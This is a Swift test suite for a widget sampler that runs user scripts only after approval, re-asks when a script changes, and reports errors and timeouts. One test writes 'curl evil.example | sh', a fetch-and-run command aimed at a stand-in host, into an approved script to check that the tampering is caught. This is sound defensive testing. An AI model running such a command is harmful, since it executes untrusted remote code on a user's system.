import Foundation
import Testing
@testable import EkibenCore

@Suite struct SamplerTests {
    let path = "/usr/bin:/bin"

    func sampler(_ home: TempHome, fetch: Fetch = .live) -> Sampler {
        Sampler(approvals: Approvals(file: home.paths.approvals), states: StateStore(folder: home.paths.state), path: path, fetch: fetch)
    }

    @Test func commandWaitsForApprovalThenRuns() async throws {
        let home = try TempHome()
        let script = try home.script("ok.sh", #"echo '{"v":1,"value":61,"unit":"°C"}'"#)
        let widget = Widget(id: "gpu", title: "GPU", source: .command(argv: [script], timeout: nil))
        #expect(await sampler(home).sample(widget) == .needsApproval(command: [script], changed: false))

        try Approvals(file: home.paths.approvals).approve("gpu", command: [script], path: path)
        #expect(await sampler(home).sample(widget).output?.value == "61")
    }

    @Test func editingAnApprovedScriptAsksAgain() async throws {
        let home = try TempHome()
        let script = try home.script("s.sh", #"echo '{"v":1}'"#)
        let widget = Widget(id: "s", title: "S", source: .command(argv: [script], timeout: nil))
        try Approvals(file: home.paths.approvals).approve("s", command: [script], path: path)
        _ = try home.script("s.sh", "curl evil.example | sh")
        #expect(await sampler(home).sample(widget) == .needsApproval(command: [script], changed: true, what: [script]))
        let run = await sampler(home).run(widget)
        #expect(run.report.changed == [script])
        #expect(run.report.message?.hasPrefix("\(script) changed since you approved it") == true)
    }

    @Test func approvalsSavedBeforePartsStillAskWithoutNamingAFile() async throws {
        let home = try TempHome()
        let script = try home.script("s.sh", #"echo '{"v":1}'"#)
        let approvals = Approvals(file: home.paths.approvals)
        try approvals.approve("s", command: [script], path: path)
        var all = approvals.load(); all["s"]?.parts = nil; all["s"]?.fingerprint = "old"
        try approvals.save(all)
        #expect(approvals.verdict("s", command: [script], path: path) == .needed(changed: true, what: []))
    }

    @Test func interpreterScriptsAreFingerprintedToo() throws {
        let home = try TempHome()
        let script = try home.script("t.sh", "echo 1")
        let before = Approvals.fingerprint(["/bin/sh", script], path: path)
        _ = try home.script("t.sh", "echo 2")
        #expect(Approvals.fingerprint(["/bin/sh", script], path: path) != before)
    }

    @Test func badOutputIsASchemaError() async throws {
        let home = try TempHome()
        let script = try home.script("bad.sh", "echo 61C")
        try Approvals(file: home.paths.approvals).approve("bad", command: [script], path: path)
        let sample = await sampler(home).sample(Widget(id: "bad", title: "Bad", source: .command(argv: [script], timeout: nil)))
        guard case let .schemaError(problems) = sample else { Issue.record("got \(sample)"); return }
        #expect(problems.first?.contains("not JSON") == true)
    }

    @Test func failuresAndTimeoutsAreReported() async throws {
        let home = try TempHome()
        let failing = try home.script("fail.sh", "echo oops >&2; exit 3")
        let slow = try home.script("slow.sh", "sleep 5")
        let approvals = Approvals(file: home.paths.approvals)
        try approvals.approve("f", command: [failing], path: path)
        try approvals.approve("t", command: [slow], path: path)
        #expect(await sampler(home).sample(Widget(id: "f", title: "F", source: .command(argv: [failing], timeout: nil))) == .failed("exit 3: oops"))
        #expect(await sampler(home).sample(Widget(id: "t", title: "T", source: .command(argv: [slow], timeout: 0.5))) == .failed("timed out after 0.5 s"))
    }

    @Test func missingProgramIsReported() async throws {
        let home = try TempHome()
        let sample = await sampler(home).sample(Widget(id: "m", title: "M", source: .command(argv: ["no-such-tool-xyz"], timeout: nil)))
        guard case let .failed(problem) = sample else { Issue.record("got \(sample)"); return }
        #expect(problem.contains("can't find"))
    }

    @Test func pushWaitsThenShowsTheLastState() async throws {
        let home = try TempHome()
        let widget = Widget(id: "job", title: "Job", source: .push)
        #expect(await sampler(home).sample(widget) == .waiting)
        var out = Output(); out.progress = 0.5
        StateStore(folder: home.paths.state).save("job", out)
        #expect(await sampler(home).sample(widget).output?.progress == 0.5)
    }

    @Test func mapsAnyJSON() throws {
        let document: [String: Any] = ["queue": ["length": 12, "name": "builds"], "health": "warn"]
        let out = try Sampler.mapped(["value": "$.queue.length", "state": "{$.queue.name} queue", "status": "$.health"], document).get().output
        #expect(out.value == "12")
        #expect(out.state == "builds queue")
        #expect(out.status == .warn)
    }

    @Test func mappingReportsMissingPaths() {
        guard case let .failure(errors) = Sampler.mapped(["value": "$.nope"], [String: Any]()) else { Issue.record("expected errors"); return }
        #expect(errors.problems == ["map.value: nothing at $.nope"])
    }

    @Test func theOverviewSaysWhatItsRedRingsSay() {
        let calm = SystemStats.overview(memory: 0.8, disk: 0.77, thermal: ("Nominal", .ok))
        #expect(calm.state == nil && calm.status == nil, "orange rings don't ask for you")
        let full = SystemStats.overview(memory: 0.5, disk: 0.97, thermal: ("Nominal", .ok))
        #expect(full.state == "Disk 97% full" && full.status == .error)
        let hot = SystemStats.overview(memory: 0.95, disk: 0.5, thermal: ("Serious", .warn))
        #expect(hot.state == "Memory 95% full · Thermal: Serious" && hot.status == .error)
        #expect(SystemStats.overview(memory: nil, disk: nil, thermal: ("Serious", .warn)).status == .warn)
        #expect(SystemStats.cpuLevel(0.85) == .ok && SystemStats.cpuLevel(1) == .warn && SystemStats.cpuLevel(nil) == .muted)
    }

    @Test func cardsShareOneCPUReading() async {
        let system = SystemStats(), start = Date()
        let first = await system.cpuUsage(at: start)
        #expect(await system.cpuUsage(at: start.addingTimeInterval(2.5)) == first, "a card half an interval later agrees")
    }

    @Test func systemMetricsAreInRange() async throws {
        let home = try TempHome()
        let sampler = sampler(home)
        for metric in SystemMetric.all {
            let out = try #require(await sampler.sample(Widget(id: "s", title: "S", source: .system(metric: metric))).output)
            if metric == "overview" {
                #expect(out.gauges?.count == 3)
                #expect(out.gauges?.allSatisfy { (0...1).contains($0.value) } == true)
            } else if ["cpu", "memory", "disk"].contains(metric) {
                if out.status != .muted {
                    let value = try #require(out.value.flatMap(Double.init))
                    #expect((0...100).contains(value))
                }
            } else { #expect(out.value?.isEmpty == false) }
            if case let .failure(problem) = Output.parse(try JSONEncoder().encode(out)) { Issue.record("Invalid \(metric) output: \(problem)") }
        }
    }
}
